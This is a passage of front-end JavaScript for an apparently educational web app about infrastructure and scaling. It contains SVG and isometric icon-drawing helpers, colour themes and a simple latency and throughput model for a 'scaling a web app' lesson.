(function(){
var reduce=false;try{reduce=window.matchMedia('(prefers-reduced-motion: reduce)').matches}catch(e){}
function $(s){return document.querySelector(s)}
function esc(s){return String(s).replace(/[&<>"]/g,function(c){return {'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;'}[c]})}
function fmt(n){return Number(n).toLocaleString('en-US')}
function clamp(v,a,b){return Math.max(a,Math.min(b,v))}
function lsGet(k,d){try{var v=localStorage.getItem('dvl:'+k);return v?JSON.parse(v):d}catch(e){return d}}
function lsSet(k,v){try{localStorage.setItem('dvl:'+k,JSON.stringify(v))}catch(e){}}

/* ---------- svg helpers ---------- */
function T(x,y,txt,cls,anchor){return '<text x="'+x+'" y="'+y+'" class="'+(cls||'lbl')+'" text-anchor="'+(anchor||'start')+'">'+esc(txt)+'</text>'}
function box(x,y,w,h,cls,r){r=r==null?10:r;return '<rect x="'+(x+5)+'" y="'+(y+5)+'" width="'+w+'" height="'+h+'" rx="'+r+'" class="shd"/><rect x="'+x+'" y="'+y+'" width="'+w+'" height="'+h+'" rx="'+r+'" class="'+(cls||'bx')+'"/>'}
function chip(cx,cy,txt,dot,dash){
  var w=Math.round(txt.length*8+26+(dot?12:0)),h=28,x=cx-w/2;
  return '<rect x="'+(x+3)+'" y="'+(cy-h/2+3)+'" width="'+w+'" height="'+h+'" rx="14" class="shd"/><rect x="'+x+'" y="'+(cy-h/2)+'" width="'+w+'" height="'+h+'" rx="14" class="chip"'+(dash?' stroke-dasharray="5 4"':'')+'/>'+
    (dot?'<circle cx="'+(x+16)+'" cy="'+cy+'" r="5" class="pk '+dot+'"/>':'')+
    '<text x="'+(cx+(dot?7:0))+'" y="'+(cy+5)+'" class="lbl" text-anchor="middle">'+esc(txt)+'</text>';
}
function packet(path,dur,begin,cls){
  if(reduce)return '';
  var tb=begin-0.2;if(tb<0)tb+=dur;
  return '<circle r="4.2" class="pk trail '+cls+'" opacity=".38"><animateMotion dur="'+dur+'s" begin="-'+tb.toFixed(2)+'s" repeatCount="indefinite" path="'+path+'"/></circle><circle r="6.5" class="pk '+cls+'"><animateMotion dur="'+dur+'s" begin="-'+begin.toFixed(2)+'s" repeatCount="indefinite" path="'+path+'"/></circle>';
}
function person(x,y,k){return '<circle cx="'+(x+13)+'" cy="'+(y+8)+'" r="8" class="pe p'+k+'"/><rect x="'+(x+1)+'" y="'+(y+19)+'" width="24" height="20" rx="8" class="pe p'+k+'"/>'}
/* ---------- icon library (original concept icons, 48x48 grid) ---------- */
var _pd=0,still=false;
function pop(inner){if(still||reduce){_pd+=45;return '<g>'+inner+'</g>'}var s='<g class="pop" style="animation-delay:'+Math.min(_pd,520)+'ms">'+inner+'</g>';_pd+=45;return s}
/* ---------- 3D clay icons (48x48) ---------- */
var C3={W:['#ffffff','#dfe4ea','#c3cbd5'],O:['#ffc58a','#ff9335','#d9690a'],B:['#e2effb','#a9c6e4','#86a8cc'],Y:['#fff0b2','#efbd45','#c99a28'],R:['#ffd0d4','#ee7480','#c9505b'],G:['#d9f4e6','#8fd1ae','#62b08a'],D:['#59626e','#39414b','#2a3038'],S:['#eef1f4','#cfd6de','#b0bac5']};
var G3={W:'gCw',O:'gCo',B:'gCb',Y:'gCy',R:'gCr',G:'gCg',D:'gCd',S:'gCs'},SP={W:'gSw',O:'gSo',B:'gSb',Y:'gSy',R:'gSr',G:'gSg',D:'gSd',S:'gSw'};
function f1(n){return (+n).toFixed(1)}
function b3(cx,by,hw,h,k,hd){
  hd=hd||hw*.5;var c=C3[k||'W'],ty=by-h,
  T=[[cx,ty-hd],[cx+hw,ty],[cx,ty+hd],[cx-hw,ty]],
  L=[[cx-hw,ty],[cx,ty+hd],[cx,by+hd],[cx-hw,by]],R=[[cx+hw,ty],[cx,ty+hd],[cx,by+hd],[cx+hw,by]];
  function pg(a,f){return '<polygon points="'+a.map(function(p){return f1(p[0])+','+f1(p[1])}).join(' ')+'" fill="'+f+'" stroke="'+f+'" stroke-width="1.2"/>'}
  return pg(L,c[1])+pg(R,c[2])+pg(T,c[0])+'<path d="M'+f1(cx-hw)+','+f1(ty)+' L'+f1(cx)+','+f1(ty+hd)+' L'+f1(cx+hw)+','+f1(ty)+'" fill="none" stroke="#fff" stroke-opacity=".85" stroke-width=".8"/>';
}
function cy3(cx,by,rx,h,k,top){
  var ry=rx*.48,t=top||C3[k||'W'][0];
  return '<path d="M'+f1(cx-rx)+','+f1(by-h)+' V'+f1(by)+' A'+f1(rx)+','+f1(ry)+' 0 0 0 '+f1(cx+rx)+','+f1(by)+' V'+f1(by-h)+'Z" fill="url(#'+G3[k||'W']+')"/><ellipse cx="'+f1(cx)+'" cy="'+f1(by-h)+'" rx="'+f1(rx)+'" ry="'+f1(ry)+'" fill="'+t+'" stroke="#fff" stroke-opacity=".8" stroke-width=".8"/>';
}
function sp3(cx,cy,r,k){return '<circle cx="'+f1(cx)+'" cy="'+f1(cy)+'" r="'+f1(r)+'" fill="url(#'+SP[k||'W']+')"/>'}
function pn3(x0,y0,W,H,fill,th){ /* upright panel along the +x iso axis, with thickness */
  th=th===undefined?2.5:th;var x1=x0+W,y1=y0+W/2,
  a=[[x0,y0],[x1,y1],[x1,y1-H],[x0,y0-H]];
  var side='<polygon points="'+f1(x1)+','+f1(y1)+' '+f1(x1+th)+','+f1(y1-th/2)+' '+f1(x1+th)+','+f1(y1-H-th/2)+' '+f1(x1)+','+f1(y1-H)+'" fill="#b6bfca"/>';
  var top='<polygon points="'+f1(x0)+','+f1(y0-H)+' '+f1(x1)+','+f1(y1-H)+' '+f1(x1+th)+','+f1(y1-H-th/2)+' '+f1(x0+th)+','+f1(y0-H-th/2)+'" fill="#f4f6f8"/>';
  return side+top+'<polygon points="'+a.map(function(p){return f1(p[0])+','+f1(p[1])}).join(' ')+'" fill="'+fill+'" stroke="'+fill+'" stroke-width="1"/>';
}
function ln3(a,col,w){return '<path d="'+a+'" fill="none" stroke="'+col+'" stroke-width="'+(w||2)+'" stroke-linecap="round" stroke-linejoin="round"/>'}
function inP(x0,y0,W,H,u,v,uw,vh,fill){ /* rect inside a pn3 panel using panel-local fractions */
  var ax=x0+W*u,ay=y0+W*u/2-H*v,bx=x0+W*(u+uw),by=y0+W*(u+uw)/2-H*v;
  return '<polygon points="'+f1(ax)+','+f1(ay)+' '+f1(bx)+','+f1(by)+' '+f1(bx)+','+f1(by-H*vh)+' '+f1(ax)+','+f1(ay-H*vh)+'" fill="'+fill+'"/>';
}
function wrap3(s){return '<g stroke="none" stroke-linejoin="round" stroke-linecap="round">'+s+'</g>'}
var HEXK={'f-ok':'O','f-bad':'R','f-wait':'Y','f-run':'B','f-s':'W','f-pad':'S'};
var ICONS3={
 user:function(o){var k=['W','O','B','Y','G','R'][((o.k||0)%6)]||'W';return wrap3(cy3(24,43,10,14,k)+sp3(24,16,9,k))},
 laptop:function(){return wrap3(b3(24,41,18,3,'W',9)+pn3(6,36,18,19,'#2b3038',2)+inP(6,36,18,19,.1,.1,.8,.8,'#e6f0fa')+inP(6,36,18,19,.18,.6,.34,.14,'#ff8a1f')+inP(6,36,18,19,.18,.78,.6,.08,'#c8d3de'))},
 server:function(o){
  var s='',k,led=(o.led==='f-bad')?'#e5545f':(o.led==='f-wait'?'#f2c744':'#ff8a1f'),kk=o.dim?'S':'W';
  for(k=2;k>=0;k--){var by=43-k*13;s+=b3(24,by,17,9,kk,8.5)+'<circle cx="'+f1(13.5)+'" cy="'+f1(by-4.2+2)+'" r="1.7" fill="'+led+'">'+(o.blink&&!reduce&&k===0?'<animate attributeName="opacity" values="1;.25;1" dur="1.4s" repeatCount="indefinite"/>':'')+'</circle>'+ln3('M19,'+f1(by-1.2+3)+' l7,3.5',"#aab4bf",1.4)}
  return wrap3(s)},
 db:function(){return wrap3(cy3(24,42,15,10,'W')+cy3(24,31,15,10,'W')+'<path d="M9,30.5 A15,7.2 0 0 0 39,30.5" fill="none" stroke="#ff8a1f" stroke-width="2"/>'+cy3(24,20,15,10,'W')+'<path d="M9,19.5 A15,7.2 0 0 0 39,19.5" fill="none" stroke="#ff8a1f" stroke-width="2"/>')},
 cloud:function(){return wrap3('<rect x="6" y="26" width="36" height="13" rx="6.5" fill="url(#gCw)"/>'+sp3(15,27,9)+sp3(26,20,12)+sp3(36,28,8.5))},
 globe:function(){return wrap3(sp3(24,24,18,'B')+'<ellipse cx="24" cy="24" rx="7.5" ry="18" fill="none" stroke="#fff" stroke-opacity=".8" stroke-width="1.4"/><path d="M7,22 Q24,30 41,22" fill="none" stroke="#ff8a1f" stroke-width="2.2"/><path d="M8,32 Q24,38 40,32M8,13 Q24,19 40,13" fill="none" stroke="#fff" stroke-opacity=".7" stroke-width="1.3"/>')},
 lb:function(){return wrap3(ln3('M4,26 H15 M30,20 L40,13 M31,26 H41 M30,32 L40,39','#ff8a1f',2)+b3(22,36,10,16,'O',5)+b3(41,17,4.5,6,'W')+b3(42,30,4.5,6,'W')+b3(41,43,4.5,6,'W'))},
 firewall:function(){return wrap3(b3(23,32,9,9,'O',4.5)+b3(12,44,10,10,'W',5)+b3(34,44,10,10,'W',5))},
 shield:function(){var d='M24,5 L39,10 V23 C39,33 32,40 24,44 C16,40 9,33 9,23 V10Z';return wrap3('<g transform="translate(0 3)"><path d="'+d+'" fill="#8ea9c7"/></g><g transform="translate(0 1.6)"><path d="'+d+'" fill="#a9c6e4"/></g><path d="'+d+'" fill="url(#gCb)" stroke="#fff" stroke-opacity=".8" stroke-width=".9"/>'+ln3('M16,24 L22,30 L33,17','#fff',3.4))},
 container:function(){return wrap3(b3(24,40,18,16,'B',9)+ln3('M12,22 V37 M17,25 V40 M7,18 V33','#86a8cc',1.4)+ln3('M31,26 V41 M36,23 V38 M41,20 V35','#7a9bc0',1.4)+'<path d="M6,22 L24,31 L42,22" fill="none" stroke="#ff8a1f" stroke-width="2"/>')},
 layers:function(){return wrap3(b3(24,43,19,6,'W',9.5)+b3(24,34,19,6,'B',9.5)+b3(24,25,19,6,'O',9.5))},
 bucket:function(){return wrap3('<path d="M8,16 L13,40 Q24,46 35,40 L40,16Z" fill="url(#gCb)"/><ellipse cx="24" cy="16" rx="16" ry="6.5" fill="#f4f8fc" stroke="#fff"/><ellipse cx="24" cy="16" rx="13" ry="4.8" fill="#9fbddb"/><path d="M10,27 Q24,34 38,27" fill="none" stroke="#ff8a1f" stroke-width="2.2"/>')},
 file:function(o){var t=o.t||'doc',acc=t==='img'?'#ff8a1f':t==='pdf'?'#e5545f':t==='html'?'#3f8fd0':'#c3cbd5';
  return wrap3(pn3(10,40,26,32,'#ffffff',2.5)+inP(10,40,26,32,.18,.5,.64,.1,acc)+inP(10,40,26,32,.18,.35,.5,.07,'#d3d9e0')+inP(10,40,26,32,.18,.22,.64,.07,'#d3d9e0')+inP(10,40,26,32,.18,.88,.35,.07,'#ff8a1f'))},
 disk:function(){return wrap3(b3(24,40,19,9,'W',9.5)+'<ellipse cx="22" cy="28.5" rx="10" ry="4.6" fill="#39414b"/><ellipse cx="22" cy="28.2" rx="3.4" ry="1.6" fill="#ff8a1f"/><circle cx="37" cy="35" r="1.8" fill="#ff8a1f"/>')},
 key:function(){return wrap3(b3(30,30,16,4,'Y',3)+'<circle cx="14" cy="24" r="9" fill="none" stroke="#c99a28" stroke-width="6.5"/><circle cx="14" cy="24" r="9" fill="none" stroke="#f6c65a" stroke-width="5"/><circle cx="14" cy="24" r="9" fill="none" stroke="#fff" stroke-opacity=".6" stroke-width="1" transform="translate(0 -1.4)"/>')},
 lock:function(){return wrap3(ln3('M15,24 V16 A9,9 0 0 1 33,16 V24','#9aa4b0',5.5)+ln3('M15,24 V16 A9,9 0 0 1 33,16 V24','#e1e6ec',3.2)+b3(24,43,13,17,'Y',6.5)+'<ellipse cx="18.5" cy="35" rx="2" ry="3" fill="#39414b"/>')},
 clock:function(){return wrap3(cy3(24,38,19,8,'W','#ffffff')+'<path d="M24,22 V29 M24,29 L31,32" fill="none" stroke="#ff8a1f" stroke-width="2.6" stroke-linecap="round" transform="translate(0 1)"/><circle cx="24" cy="30" r="1.8" fill="#39414b"/>')},
 gear:function(){var s='',a,pts=[];for(a=0;a<360;a+=45){pts.push([24+18*Math.cos(a*Math.PI/180),30+9*Math.sin(a*Math.PI/180)])}
  pts.sort(function(p,q){return p[1]-q[1]});pts.forEach(function(p){s+=b3(p[0],p[1]+5,3.2,7,'S',1.8)});
  return wrap3(cy3(24,37,15,8,'S','#f4f6f8')+s.replace(/<\/?$/,'')+'<ellipse cx="24" cy="29" rx="6" ry="2.9" fill="#39414b"/><ellipse cx="24" cy="28.4" rx="3.2" ry="1.5" fill="#ff8a1f"/>')},
 commit:function(){return wrap3(b3(24,30,22,3,'S',4)+sp3(24,24,9,'W')+'<circle cx="24" cy="24" r="9" fill="none" stroke="#ff8a1f" stroke-width="3"/>')},
 branch:function(){return wrap3(ln3('M13,14 V34 M35,20 C35,30 22,31 13,34','#aab4bf',3.6)+ln3('M13,14 V34 M35,20 C35,30 22,31 13,34','#eef1f4',1.6)+sp3(13,11,6)+sp3(13,38,6,'O')+sp3(35,16,6))},
 flask:function(){return wrap3('<path d="M19,5 H29 V19 L41,40 Q43,45 38,45 H10 Q5,45 7,40 L19,19Z" fill="url(#gCb)" opacity=".85"/><path d="M14,32 H34 L41,40 Q43,45 38,45 H10 Q5,45 7,40Z" fill="url(#gCo)"/><ellipse cx="24" cy="5.5" rx="5.5" ry="2" fill="#fff" stroke="#c3cbd5" stroke-width=".8"/><path d="M20,10 V19" stroke="#fff" stroke-opacity=".9" stroke-width="1.6" stroke-linecap="round"/>')},
 pkg:function(){return wrap3(b3(24,42,17,22,'Y',8.5)+'<polygon points="24,12.5 24,34.5 28.5,36.7 28.5,14.7" fill="#fff" opacity=".9"/><polygon points="24,12.5 28.5,14.7 24,16.9 19.5,14.7" fill="#fff"/>')},
 window:function(){return wrap3(pn3(5,40,34,30,'#ffffff',3)+inP(5,40,34,30,0,.82,1,.18,'#e4e8ed')+'<circle cx="9.5" cy="15.7" r="1.4" fill="#e5545f"/><circle cx="13.5" cy="17.7" r="1.4" fill="#f2c744"/><circle cx="17.5" cy="19.7" r="1.4" fill="#3fae78"/>'+inP(5,40,34,30,.1,.6,.8,.12,'#ffb066')+inP(5,40,34,30,.1,.4,.5,.07,'#d3d9e0')+inP(5,40,34,30,.1,.25,.65,.07,'#d3d9e0'))},
 rocket:function(){return wrap3(b3(10,36,4,8,'O',2)+b3(38,36,4,8,'O',2)+'<ellipse cx="24" cy="44" rx="4" ry="2" fill="#ffb066"/><path d="M17,14 Q24,0 31,14 V34 H17Z" fill="url(#gCw)"/><path d="M17,14 Q24,0 31,14Z" fill="url(#gCo)"/><circle cx="24" cy="22" r="4.2" fill="#8fb4da" stroke="#fff" stroke-width="1.2"/><ellipse cx="24" cy="34" rx="7" ry="3.2" fill="#ff9335"/>')},
 folder:function(){return wrap3(b3(18,38,9,22,'Y',4.5)+b3(24,42,19,15,'Y',9.5)+'<path d="M5,33 L24,42 L43,33" fill="none" stroke="#fff" stroke-opacity=".7" stroke-width="1"/>')},
 clipboard:function(){return wrap3(pn3(9,41,28,34,'#ffffff',2.8)+inP(9,41,28,34,.16,.62,.1,.09,'#ff8a1f')+inP(9,41,28,34,.34,.62,.5,.07,'#d3d9e0')+inP(9,41,28,34,.16,.42,.1,.09,'#ff8a1f')+inP(9,41,28,34,.34,.42,.5,.07,'#d3d9e0')+inP(9,41,28,34,.16,.22,.1,.09,'#d3d9e0')+b3(23,9,5,3,'D',2.5))},
 pod:function(o){var k=HEXK[o.f||'f-ok']||'O',c=C3[k],ry=8.5,rx=17,ty=17,h=16,
  H=function(cy){return [[24+rx,cy],[24+rx/2,cy+ry*.87],[24-rx/2,cy+ry*.87],[24-rx,cy],[24-rx/2,cy-ry*.87],[24+rx/2,cy-ry*.87]]};
  var T=H(ty),B=H(ty+h),pg=function(a,f){return '<polygon points="'+a.map(function(p){return f1(p[0])+','+f1(p[1])}).join(' ')+'" fill="'+f+'" stroke="'+f+'" stroke-width="1"/>'};
  var s=pg([T[3],T[2],B[2],B[3]],c[1])+pg([T[2],T[1],B[1],B[2]],c[1])+pg([T[1],T[0],B[0],B[1]],c[2])+pg(T,c[0]);
  return wrap3(s+'<ellipse cx="24" cy="'+f1(ty)+'" rx="9" ry="4.4" fill="#fff" opacity=".95"/><ellipse cx="24" cy="'+f1(ty)+'" rx="4.4" ry="2.1" fill="'+c[1]+'"/>')}
};

var ICONS={
 user:function(o){var c='f-p'+(o.k||0);return '<circle cx="24" cy="15" r="8" class="'+c+'"/><path d="M8 43c0-9 7-15 16-15s16 6 16 15z" class="'+c+'"/>'},
 laptop:function(){return '<rect x="9" y="9" width="30" height="22" rx="3" class="f-s"/><rect x="13" y="13" width="22" height="14" rx="1.5" class="f-run"/><path d="M4 36h40l-3 6H7z" class="f-pad"/>'},
 server:function(o){
  var led=o.led||'f-res',s='',k,y;
  for(k=0;k<3;k++){
    y=5+k*13;
    s+='<rect x="5" y="'+y+'" width="38" height="11" rx="3" class="'+(o.dim?'f-pad':'f-s')+'"/><circle cx="12" cy="'+(y+5.5)+'" r="2.4" class="'+led+'">'+(o.blink&&!reduce?'<animate attributeName="opacity" values="1;.2;1" dur="1.4s" begin="-'+(k*0.4)+'s" repeatCount="indefinite"/>':'')+'</circle><path d="M22 '+(y+5.5)+'h15"/>';
  }
  return s;
 },
 db:function(){return '<path d="M8 12v24c0 3.3 7.2 6 16 6s16-2.7 16-6V12z" class="f-run"/><path d="M8 24c0 3.3 7.2 6 16 6s16-2.7 16-6"/><ellipse cx="24" cy="12" rx="16" ry="6" class="f-s"/>'},
 cloud:function(){return '<path d="M14 38a9 9 0 0 1 0-18 12 12 0 0 1 23-3 10 10 0 0 1 0 21z" class="f-s"/>'},
 globe:function(){return '<circle cx="24" cy="24" r="17" class="f-run"/><ellipse cx="24" cy="24" rx="7" ry="17"/><path d="M7 24h34M10 14q14 6 28 0M10 34q14-6 28 0"/>'},
 lb:function(){return '<path d="M3 24h10"/><path d="M28 20l11-9M29 24h10M28 28l11 9"/><circle cx="21" cy="24" r="8" class="f-ok"/><path d="M18 24h6M21 21v6"/><circle cx="42" cy="11" r="3.5" class="f-req"/><circle cx="42" cy="24" r="3.5" class="f-req"/><circle cx="42" cy="37" r="3.5" class="f-req"/>'},
 firewall:function(){return '<rect x="5" y="9" width="38" height="30" rx="3" class="f-wait"/><path d="M5 19h38M5 29h38M19 9v10M31 9v10M13 19v10M25 19v10M37 19v10M19 29v10M31 29v10"/>'},
 shield:function(){return '<path d="M24 4l16 6v12c0 11-7 18-16 22-9-4-16-11-16-22V10z" class="f-run"/><path d="M16 24l6 6 11-12"/>'},
 container:function(){return '<rect x="4" y="11" width="40" height="26" rx="3" class="f-run"/><path d="M12 15v18M20 15v18M28 15v18M36 15v18"/>'},
 layers:function(){return '<rect x="6" y="6" width="36" height="9" rx="3" class="f-ok"/><rect x="6" y="19" width="36" height="9" rx="3" class="f-run"/><rect x="6" y="32" width="36" height="9" rx="3" class="f-pad"/>'},
 bucket:function(){return '<path d="M7 14h34l-4 25a4 4 0 0 1-4 3.5H15a4 4 0 0 1-4-3.5z" class="f-run"/><ellipse cx="24" cy="14" rx="17" ry="5" class="f-s"/><path d="M11 26h26"/>'},
 file:function(o){
  var t=o.t||'doc',d='';
  if(t==='img')d='<path d="M14 38l8-10 6 7 5-5 6 8z" class="f-ok"/><circle cx="31" cy="22" r="3" class="f-slow"/>';
  else if(t==='pdf')d='<rect x="11" y="26" width="27" height="10" class="f-bad"/>';
  else if(t==='html')d='<path d="M21 24l-6 7 6 7M28 24l6 7-6 7"/>';
  else d='<path d="M17 24h14M17 30h14M17 36h9"/>';
  return '<path d="M11 4h18l9 9v31H11z" class="f-s"/><path d="M29 4v9h9"/>'+d;
 },
 disk:function(){return '<rect x="5" y="11" width="38" height="26" rx="5" class="f-pad"/><circle cx="19" cy="24" r="7" class="f-s"/><circle cx="19" cy="24" r="2" class="f-ink"/><path d="M31 18h8M31 24h8"/><circle cx="37" cy="31" r="2" class="f-res"/>'},
 key:function(){return '<circle cx="15" cy="24" r="8" class="f-wait"/><path d="M23 24h20M36 24v7M42 24v5"/>'},
 lock:function(){return '<rect x="9" y="21" width="30" height="21" rx="4" class="f-wait"/><path d="M15 21v-6a9 9 0 0 1 18 0v6"/><circle cx="24" cy="31" r="2.5" class="f-ink"/>'},
 clock:function(){return '<circle cx="24" cy="24" r="18" class="f-s"/><path d="M24 12v13l9 5"/>'},
 gear:function(o){
  var t='',a;
  for(a=0;a<360;a+=45)t+='<rect x="21" y="3" width="6" height="9" rx="1.5" transform="rotate('+a+' 24 24)" class="f-pad"/>';
  return '<g>'+(o.spin&&!reduce?'<animateTransform attributeName="transform" type="rotate" from="0 24 24" to="360 24 24" dur="4s" repeatCount="indefinite"/>':'')+t+'<circle cx="24" cy="24" r="14" class="f-pad"/><circle cx="24" cy="24" r="5" class="f-s"/></g>';
 },
 commit:function(){return '<path d="M2 24h14M32 24h14"/><circle cx="24" cy="24" r="8" class="f-s"/>'},
 branch:function(){return '<path d="M13 14v20M35 20c0 9-10 8-22 14"/><circle cx="13" cy="10" r="5" class="f-s"/><circle cx="13" cy="38" r="5" class="f-s"/><circle cx="35" cy="16" r="5" class="f-s"/>'},
 flask:function(){return '<path d="M18 5h12M20 5v14L8 39a3 3 0 0 0 2.6 4.5h26.8A3 3 0 0 0 40 39L28 19V5" class="f-s"/><path d="M13 32h22l4 7a2 2 0 0 1-1.8 3H10.8A2 2 0 0 1 9 39z" class="f-ok"/>'},
 pkg:function(){return '<path d="M24 4l17 9v22l-17 9-17-9V13z" class="f-wait"/><path d="M7 13l17 9 17-9M24 22v22"/>'},
 window:function(){return '<rect x="4" y="8" width="40" height="32" rx="4" class="f-s"/><path d="M4 18h40"/><circle cx="10" cy="13" r="1.6" class="f-red"/><circle cx="16" cy="13" r="1.6" class="f-queue"/><circle cx="22" cy="13" r="1.6" class="f-res"/><rect x="9" y="23" width="14" height="12" class="f-run"/>'},
 rocket:function(){return '<path d="M24 3c8 6 10 15 8 26H16C14 18 16 9 24 3z" class="f-s"/><circle cx="24" cy="17" r="4" class="f-run"/><path d="M16 29l-7 7 3 3 5-4M32 29l7 7-3 3-5-4" class="f-bad"/><path d="M20 33c1 5 2 8 4 11 2-3 3-6 4-11" class="f-wait"/>'},
 folder:function(){return '<path d="M4 12h15l5 6h20v23H4z" class="f-wait"/><path d="M4 18h40"/>'},
 clipboard:function(){return '<rect x="9" y="8" width="30" height="35" rx="4" class="f-s"/><rect x="17" y="4" width="14" height="8" rx="3" class="f-pad"/><path d="M15 22l3 3 5-6M27 22h8M15 33l3 3 5-6M27 33h8"/>'},
 pod:function(o){return '<path d="M24 4l17 10v20L24 44 7 34V14z" class="'+(o.f||'f-ok')+'"/><rect x="16" y="18" width="16" height="13" rx="2" class="f-s"/>'}
};
function ext(body){
  if(!ISOK.clay)return body;
  return '<g class="ib" transform="translate(0 4.2)">'+body+'</g><g class="ib" transform="translate(0 2.8)">'+body+'</g><g class="ib" transform="translate(0 1.4)">'+body+'</g><g class="ih" transform="translate(0 -.9)">'+body+'</g>'+body;
}
function ic(name,x,y,size,o){
  o=o||{};
  var s=size/48,body=ICONS3[name](o);
  if(o.run&&!reduce&&name!=='gear')body='<g><animateTransform attributeName="transform" type="rotate" values="-6 24 24;6 24 24;-6 24 24" dur="0.8s" repeatCount="indefinite"/>'+body+'</g>';
  return '<g class="i" transform="translate('+x+' '+y+') scale('+s.toFixed(3)+')" stroke-width="'+(2.6/s).toFixed(2)+'"'+(o.dim?' opacity=".5"':'')+'>'+body+'</g>';
}
function icSvg(name,px,o){return '<svg class="i" viewBox="0 0 48 48" width="'+px+'" height="'+px+'" stroke-width="2.6" aria-hidden="true">'+ICONS3[name](o||{})+'</svg>'}


/* ---------- state ---------- */
var LESSONS=[];
var cur=null, idx=0, timers=[], PG={}, gameOn=false;
function later(a,b){var fn=typeof a==='function'?a:b,ms=typeof a==='function'?b:a;timers.push(setTimeout(fn,ms))}
function clearTimers(){timers.forEach(clearTimeout);timers=[]}
function getPG(L){if(!PG[L.id])PG[L.id]=L.pg.init();return PG[L.id]}

/* =========================================================
   LESSON 1: scaling a web app
   ========================================================= */
function scaleModel(s){
  var failed=s.failed&&s.servers>1;
  var healthy=s.servers-(failed?1:0), load=s.users*0.05, cap=healthy*60, u=load/cap, m={healthy:healthy,load:load,cap:cap,u:u,failed:failed};
  if(u>=1){m.p50='timeout';m.p99='timeout';m.thr=Math.round(cap)}
  else{var p=Math.round(120/(1-0.9*Math.min(u,0.97)));m.p50=p+' ms';m.p99=Math.round(p*(1.4+2*u))+' ms';m.thr=Math.round(load)}
  m.util=Math.round(Math.min(u,1)*100);
  return m;
}
function scaleMetrics(s){
  var m=scaleModel(s), st=m.u>=1?'bad':(m.u>0.7?'warn':'ok');
  return [['P50 latency',m.p50,st],['P99 latency',m.p99,st],['Throughput',m.thr+' req/s',m.load>m.cap?'bad':'ok'],['Utilization',m.util+'%',st]];
}
/* ---------- isometric toolkit ---------- */
var IW=22,IH=12.5,IOX=320,IOY=56;
function P(x,y,z){return [IOX+(x-y)*IW,IOY+(x+y)*IH-(z||0)]}
function pts(a){return a.map(function(p){return p[0].toFixed(1)+','+p[1].toFixed(1)}).join(' ')}
function poly(a,fill,st,sw,extra){return '<polygon points="'+pts(a)+'" fill="'+fill+'" stroke="'+st+'" stroke-width="'+sw+'" stroke-linejoin="round"'+(extra||'')+'/>'}
var PAL={
  metal:['#eef5f8','#b3c5d0','#8196a4'],teal:['#ffc58a','#25ab9b','#187c70'],dark:['#1d3947','#142b36','#0e1f29'],
  red:['#ff9aa4','#d24a58','#9c3340'],amber:['#ffe48f','#d9a83c','#9c7626'],blue:['#9adcff','#3a9fd9','#2a7099'],
  green:['#a4f7cf','#33b67e','#21835c'],slab:['#0f202b','#0a1720','#07111a'],grey:['#7d8f9a','#5b6c77','#46555f'],
  purple:['#d2b0ff','#8d62d6','#65449e']
};
var PAL_DARK=JSON.parse(JSON.stringify(PAL)),ISOK;
var PAL_CLAY={metal:['#ffffff','#d6dce3','#b7c0ca'],teal:['#ffd4a6','#ff9a3c','#e0770f'],dark:['#f6f7f9','#e4e8ec','#d3d9df'],red:['#ffc2c8','#ee6f7a','#c9505b'],amber:['#ffeaa0','#f0bb3f','#c6962a'],blue:['#d6e8f8','#9fc2e6','#7a9fc9'],green:['#d3f2e1','#86cfa8','#62b08a'],slab:['#f5f7f9','#e9ecf0','#d8dde3'],grey:['#d3d9df','#b8c0c9','#9ea8b2'],purple:['#ece0ff','#c3a6ee','#a283d4']};
function isoTheme(){
  var d=false,src=PAL_CLAY,k;
  for(k in src)PAL[k]=src[k];
  ISOK=d?{edge:'rgba(3,12,18,.85)',shc:'#000',sho:.42,slot:'#0a1720',card:'rgba(6,14,21,.9)',idle:'#2a6670',floor:'#ff8a1f',flo:.09,amb:'#ff8a1f',ambo:.16,clay:0,node:'#0b1a24',gs:'0 0 8px ',pg:.16,hi:.5,panel:'fill-opacity=".05"'}:
         {edge:'rgba(105,118,138,.55)',shc:'#3a4658',sho:.07,slot:'#2b3038',card:'rgba(255,255,255,.96)',idle:'#b4bcc6',floor:'#8a96a5',flo:.16,amb:'#ffffff',ambo:.9,clay:1,node:'#ffffff',gs:'0 0 4px ',pg:.07,hi:.9,panel:'fill-opacity=".35"'};
}
isoTheme();
/* colour helpers and gradients */
var GID=0;
function hx(h){h=h.replace('#','');return [parseInt(h.substr(0,2),16),parseInt(h.substr(2,2),16),parseInt(h.substr(4,2),16)]}
function mixc(h,f){var c=hx(h),t=f<0?0:255,k=Math.abs(f);return 'rgb('+c.map(function(v){return Math.round(v+(t-v)*k)}).join(',')+')'}
function lg(c1,c2,x1,y1,x2,y2){var id='g'+(++GID);return ['<linearGradient id="'+id+'" x1="'+x1+'" y1="'+y1+'" x2="'+x2+'" y2="'+y2+'"><stop offset="0" stop-color="'+c1+'"/><stop offset="1" stop-color="'+c2+'"/></linearGradient>','url(#'+id+')']}
function isoDefs(){return '<defs><filter id="bl3" x="-30%" y="-30%" width="160%" height="160%"><feGaussianBlur stdDeviation="3"/></filter><filter id="bl7" x="-40%" y="-40%" width="180%" height="180%"><feGaussianBlur stdDeviation="9"/></filter><radialGradient id="fadeg"><stop offset="0" stop-color="#fff"/><stop offset=".7" stop-color="#fff" stop-opacity=".55"/><stop offset="1" stop-color="#000"/></radialGradient><mask id="fm" maskUnits="userSpaceOnUse" x="-100" y="-60" width="900" height="560"><rect x="-100" y="-60" width="900" height="560" fill="url(#fadeg)" transform="translate(0,0)"/></mask><radialGradient id="amb" cx=".5" cy=".55" r=".6"><stop offset="0" stop-color="'+ISOK.amb+'" stop-opacity="'+ISOK.ambo+'"/><stop offset="1" stop-color="'+ISOK.amb+'" stop-opacity="0"/></radialGradient></defs>'}
/* faint isometric floor under the whole scene, with a soft ambient glow */
function isoFloor(){
  if(ISOK.clay)return '<ellipse cx="'+IOX+'" cy="'+(IOY+170)+'" rx="360" ry="185" fill="url(#amb)"/>';
  var g='<ellipse cx="'+IOX+'" cy="'+(IOY+170)+'" rx="330" ry="170" fill="url(#amb)"/><g mask="url(#fm)" stroke="'+ISOK.floor+'" stroke-opacity="'+ISOK.flo+'" stroke-width="1" fill="none">',i,a,b;
  for(i=-3;i<=17;i++){a=P(i,-3,0);b=P(i,17,0);g+='<path d="M'+a[0].toFixed(0)+','+a[1].toFixed(0)+' L'+b[0].toFixed(0)+','+b[1].toFixed(0)+'"/>';a=P(-3,i,0);b=P(17,i,0);g+='<path d="M'+a[0].toFixed(0)+','+a[1].toFixed(0)+' L'+b[0].toFixed(0)+','+b[1].toFixed(0)+'"/>'}
